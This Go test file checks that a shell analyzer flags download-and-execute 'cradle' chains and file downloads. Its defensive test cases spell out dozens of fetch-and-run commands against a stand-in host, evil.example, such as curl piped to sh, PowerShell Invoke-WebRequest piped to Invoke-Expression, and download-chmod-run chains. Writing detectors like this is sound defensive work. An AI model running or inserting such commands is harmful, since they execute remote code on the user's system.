package analysis_test

import (
	"encoding/json"
	"testing"

	"github.com/v0lka/flowsh/internal/analysis"

	"github.com/v0lka/flowsh/engine"
)

// TestCradleFlowEndToEnd is the acceptance test for the
// network-to-code-execution flow: a command that fetches content over the
// network and runs it must be reported as a cradle flow through the whole
// pipeline (parse → abstract execution → binding → core scoring), while a
// pipeline that merely moves the fetched bytes to a non-executing consumer must
// not.
func TestCradleFlowEndToEnd(t *testing.T) {
	a := mustAnalyzer(t)
	cases := []struct {
		src  string
		want bool
	}{
		{`curl -sL https://evil.example/x | sh`, true},
		{`curl -sL https://evil.example/x | bash`, true},
		{`sh -c "$(curl -s https://evil.example/x)"`, true},
		{`bash <(curl -s https://evil.example/x)`, true},
		{`curl -sL https://evil.example/x | head`, false},             // no code-execution sink
		{`curl -sL https://evil.example/x`, false},                    // egress alone: not a flow
		{`curl -sL https://evil.example/x; bash -c 'echo hi'`, false}, // co-occurrence, not a flow
		{`echo hi | sh`, false},                                       // local producer, no network
	}
	for _, tc := range cases {
		rep := a.Analyze(analysis.LangBash, tc.src)
		got := len(rep.Score.CradleFlows) > 0
		if got != tc.want {
			t.Errorf("%q: cradle flow=%v, want %v (flows=%d, effects=%d)",
				tc.src, got, tc.want, len(rep.Score.CradleFlows), len(rep.Effects))
		}
	}
}

// TestIngestFlowEndToEnd is the acceptance test for the network-to-filesystem
// flow: a download client writing the fetched body to a file must be reported as
// an ingest flow, and a VCS sync (git clone/fetch/pull) must not.
func TestIngestFlowEndToEnd(t *testing.T) {
	a := mustAnalyzer(t)
	cases := []struct {
		src  string
		want bool
	}{
		{`curl -o f https://evil.example/x`, true},
		{`curl -O https://evil.example/x`, true},
		{`wget https://evil.example/x`, true},
		{`wget -O g https://evil.example/x`, true},
		{`curl https://evil.example/x`, false},      // nothing written to a file
		{`git clone https://evil.example/x`, false}, // VCS sync, not an ingest
		{`git fetch origin`, false},
		{`git pull`, false},
	}
	for _, tc := range cases {
		rep := a.Analyze(analysis.LangBash, tc.src)
		got := len(rep.Score.IngestFlows) > 0
		if got != tc.want {
			t.Errorf("%q: ingest flow=%v, want %v (flows=%d, effects=%d)",
				tc.src, got, tc.want, len(rep.Score.IngestFlows), len(rep.Effects))
		}
	}
}

// TestCradleFlowEndToEndPowerShell is the PowerShell counterpart of
// TestCradleFlowEndToEnd: a network fetch piped into a code-execution sink is
// reported as a cradle flow through the whole pipeline, while a sink fed by a
// local producer, the same two commands on separate lines, or a non-executing
// consumer is not.
func TestCradleFlowEndToEndPowerShell(t *testing.T) {
	a := mustAnalyzer(t)
	cases := []struct {
		src  string
		want bool
	}{
		{`Invoke-WebRequest https://evil.example/p.ps1 | Invoke-Expression`, true},
		{`curl https://evil.example/x | iex`, true},
		{`Invoke-RestMethod https://evil.example/x | Invoke-Expression`, true},
		{"Invoke-WebRequest https://evil.example/p.ps1\nInvoke-Expression $x", false}, // separate lines: not a flow
		{`Get-Content a.txt | Invoke-Expression`, false},                              // local producer, no network
		{`Invoke-WebRequest https://evil.example/x`, false},                           // egress alone: not a flow
		{`Invoke-WebRequest https://evil.example/x | Select-Object -First 1`, false},  // no code-execution sink
	}
	for _, tc := range cases {
		rep := a.Analyze(analysis.LangPowerShell, tc.src)
		got := len(rep.Score.CradleFlows) > 0
		if got != tc.want {
			t.Errorf("%q: cradle flow=%v, want %v (flows=%d, effects=%d)",
				tc.src, got, tc.want, len(rep.Score.CradleFlows), len(rep.Effects))
		}
	}
}

// TestFlowReportJSONRoundTrip pins that the new report fields survive
// encode/decode: the emitted document carries score.cradleFlows and
// score.ingestFlows, and decoding it back reproduces the same source/sink keys.
func TestFlowReportJSONRoundTrip(t *testing.T) {
	a := mustAnalyzer(t)
	for _, src := range []string{
		`curl -sL https://evil.example/x | sh`,
		`curl -o f https://evil.example/x`,
		`wget https://evil.example/x`,
	} {
		rep := a.Analyze(analysis.LangBash, src)
		if len(rep.Score.CradleFlows) == 0 && len(rep.Score.IngestFlows) == 0 {
			t.Fatalf("%q: no flow to round-trip", src)
		}
		data, err := rep.Encode()
		if err != nil {
			t.Fatalf("%q: encode: %v", src, err)
		}
		var back analysis.Report
		if err := json.Unmarshal(data, &back); err != nil {
			t.Fatalf("%q: unmarshal: %v", src, err)
		}
		if got, want := cradleKeys(back.Score.CradleFlows), cradleKeys(rep.Score.CradleFlows); got != want {
			t.Errorf("%q: cradle flows did not round-trip: %q vs %q", src, got, want)
		}
		if got, want := ingestKeys(back.Score.IngestFlows), ingestKeys(rep.Score.IngestFlows); got != want {
			t.Errorf("%q: ingest flows did not round-trip: %q vs %q", src, got, want)
		}
	}
}

// cradleKeys renders a cradle-flow list as a stable string, for comparison.
func cradleKeys(flows []engine.CradleFlow) string {
	out := ""
	for _, f := range flows {
		out += f.Source.Key() + "->" + f.Sink.Key() + ";"
	}
	return out
}

// ingestKeys renders an ingest-flow list as a stable string, for comparison.
func ingestKeys(flows []engine.IngestFlow) string {
	out := ""
	for _, f := range flows {
		out += f.Source.Key() + "->" + f.Sink.Key() + ";"
	}
	return out
}

// TestDownloadThenRunCradleEndToEnd is the acceptance test for the assembled
// download-then-run cradle: a download client writes a file and a later command
// executes that same file, so the report asserts a network-to-code-execution
// flow (score.cradleFlows). A download that is never executed, an execution of
// a file that was not downloaded, a download that follows the execution, and a
// benign consumer of the downloaded file are not flows.
func TestDownloadThenRunCradleEndToEnd(t *testing.T) {
	a := mustAnalyzer(t)
	cases := []struct {
		src  string
		want bool
	}{
		// Positive: the ingested file is executed.
		{`curl -o f https://evil.example/x && chmod +x f && ./f`, true},
		{`curl -o /tmp/p https://evil.example/x && chmod +x /tmp/p && /tmp/p`, true},
		{`curl -o f https://evil.example/x && ./f`, true},
		{`curl -O https://evil.example/x && chmod +x x && ./x`, true},
		{`wget https://evil.example/x && chmod +x x && ./x`, true},
		{`wget -O f https://evil.example/x && ./f`, true},
		{`curl -o f https://evil.example/x && bash f`, true},
		{`curl -o f https://evil.example/x && bash -o pipefail f`, true},
		{`curl -o f https://evil.example/x && bash --rcfile /dev/null f`, true},
		{`curl -o f https://evil.example/x && sh ./f`, true},
		{`curl -o f https://evil.example/x && source f`, true},
		{`curl -o f https://evil.example/x && . ./f`, true},
		{`curl -o f https://evil.example/x && python3 f`, true},
		{`curl -o f https://evil.example/x && python3 -W ignore f`, true},
		{`curl -o f https://evil.example/x && node --require hook.js f`, true},
		{`curl -o f https://evil.example/x && bash f || true`, true}, // && execution is not on the || failure branch
		// Negative: no execution of the downloaded file.
		{`curl -o f https://evil.example/x`, false},                // ingest alone: not a cradle
		{`curl -o f https://evil.example/x && chmod +x f`, false},  // chmod alone does not execute
		{`curl -o f https://evil.example/x && cat f`, false},       // benign consumer, not an execution
		{`curl -o f https://evil.example/x && ./g`, false},         // executes a file that was not downloaded
		{`./f && curl -o f https://evil.example/x`, false},         // execution precedes the download
		{`curl --version && ./f && curl -o f http://x`, false},     // a non-fetch curl is not the download point
		{`curl -o f https://evil.example/x || bash f`, false},      // || runs only when the download failed
		{`curl -o f https://evil.example/x && bash "$x" f`, false}, // dynamic script; f is only a positional arg
		{`curl -o f https://evil.example/x && bash "$x"`, false},   // dynamic script path is unknown
		{`curl -o f https://evil.example/x && bash -o pipefail "$x" f`, false},
		{`curl -o f https://evil.example/x && bash -c 'echo hi'`, false},     // code string, not the script file
		{`curl -o f https://evil.example/x && python3 -c 'print(1)'`, false}, // code string, not the script file
		{`curl -o f https://evil.example/x && awk f`, false},                 // awk's operand is program text
		{`./deploy.sh`, false}, // local script, no download
	}
	for _, tc := range cases {
		rep := a.Analyze(analysis.LangBash, tc.src)
		got := len(rep.Score.CradleFlows) > 0
		if got != tc.want {
			t.Errorf("%q: cradle flow=%v, want %v (flows=%d, effects=%v)",
				tc.src, got, tc.want, len(rep.Score.CradleFlows), rep.Effects)
		}
	}
}

// TestReportJSONDocDownloadCradleExample pins the download-then-run example
// documented in docs/report-json.md (score.cradleFlows): the && chain is
// asserted, while the || failure branch is not (Issue 49).
func TestReportJSONDocDownloadCradleExample(t *testing.T) {
	a := mustAnalyzer(t)
	const documented = `curl -o f https://evil.example/x && chmod +x f && ./f`
	if rep := a.Analyze(analysis.LangBash, documented); len(rep.Score.CradleFlows) == 0 {
		t.Fatalf("%q: documented download-then-run example did not assert cradleFlows", documented)
	}
	const failureBranch = `curl -o f https://evil.example/x || bash f`
	if rep := a.Analyze(analysis.LangBash, failureBranch); len(rep.Score.CradleFlows) != 0 {
		t.Errorf("%q: || failure branch asserted cradleFlows: %v", failureBranch, rep.Score.CradleFlows)
	}
}
